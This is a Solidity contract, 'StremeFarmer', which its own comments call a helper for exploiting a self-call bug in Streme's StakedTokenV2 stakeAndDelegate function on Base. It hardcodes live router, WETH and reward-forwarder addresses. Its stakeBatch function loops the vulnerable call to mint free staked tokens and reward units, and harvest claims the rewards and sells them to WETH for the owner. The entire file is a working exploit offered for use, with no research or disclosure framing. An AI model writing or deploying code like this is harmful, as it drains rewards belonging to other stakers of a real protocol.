// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20F {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETHF is IERC20F {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IStakedTokenF {
    function stakeAndDelegate(address delegateTo, uint256 amount) external;
}
interface IGDAv1ForwarderF {
    function claimAll(address pool, address member, bytes calldata userData) external returns (bool);
}
interface ISwapRouterF {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    struct ExactOutputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 amountOut; uint256 amountInMaximum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
    function exactOutputSingle(ExactOutputSingleParams calldata) external payable returns (uint256);
}

/// @notice Guarded helper for the Streme StakedTokenV2 stakeAndDelegate self-call exploit.
/// Owner-only. All funds stay under owner control; helper only holds stTokens/GDA units
/// while farming and WETH temporarily during donation purchases.
contract StremeFarmer {
    address public constant ROUTER = 0x2626664c2603336E57B271c5C0b26F421741e481; // Uniswap V3 SwapRouter02 (Base)
    address public constant WETH = 0x4200000000000000000000000000000000000006;
    address public constant GDA_FORWARDER = 0x6DA13Bde224A05a288748d857b9e7DDEffd1dE08;
    address public immutable owner;

    modifier onlyOwner() { require(msg.sender == owner, "not owner"); _; }
    constructor() { owner = msg.sender; }

    /// @notice Wrap ETH held by this helper into WETH.
    function wrap() external payable onlyOwner {
        IWETHF(WETH).deposit{value: msg.value}();
    }

    /// @notice Unwrap all WETH held by helper and send ETH to owner.
    function unwrapAll() external onlyOwner {
        uint256 b = IERC20F(WETH).balanceOf(address(this));
        if (b > 0) IWETHF(WETH).withdraw(b);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "eth transfer");
    }

    /// @notice Transfer all WETH held by helper to owner (without unwrapping).
    function refundWeth() external onlyOwner {
        uint256 b = IERC20F(WETH).balanceOf(address(this));
        if (b > 0) IERC20F(WETH).transfer(owner, b);
    }

    /// @notice Buy exact token amount with helper WETH and transfer it to the StakedToken clone.
    function donate(address token, address staked, uint256 amountOut) external onlyOwner {
        if (amountOut == 0) return;
        uint256 wethBal = IERC20F(WETH).balanceOf(address(this));
        IERC20F(WETH).approve(ROUTER, type(uint256).max);
        ISwapRouterF(ROUTER).exactOutputSingle(ISwapRouterF.ExactOutputSingleParams({
            tokenIn: WETH,
            tokenOut: token,
            fee: 10000,
            recipient: address(this),
            amountOut: amountOut,
            amountInMaximum: wethBal,
            sqrtPriceLimitX96: 0
        }));
        IERC20F(token).transfer(staked, amountOut);
    }

    /// @notice Repeatedly call the vulnerable stakeAndDelegate; each call mints free stTokens
    /// and credits GDA units to this helper without moving underlying tokens.
    function stakeBatch(address staked, uint256 amount, uint256 n) external onlyOwner {
        for (uint256 i; i < n; i++) IStakedTokenF(staked).stakeAndDelegate(address(this), amount);
    }

    /// @notice Claim accrued GDA rewards for this helper and sell them to WETH for owner.
    function harvest(address gdaPool, address token, uint256 minOutWei) external onlyOwner returns (uint256 out) {
        IGDAv1ForwarderF(GDA_FORWARDER).claimAll(gdaPool, address(this), "");
        uint256 bal = IERC20F(token).balanceOf(address(this));
        if (bal > 0) {
            IERC20F(token).approve(ROUTER, bal);
            out = ISwapRouterF(ROUTER).exactInputSingle(ISwapRouterF.ExactInputSingleParams({
                tokenIn: token,
                tokenOut: WETH,
                fee: 10000,
                recipient: owner,
                amountIn: bal,
                amountOutMinimum: minOutWei,
                sqrtPriceLimitX96: 0
            }));
        }
    }

    receive() external payable {}
}
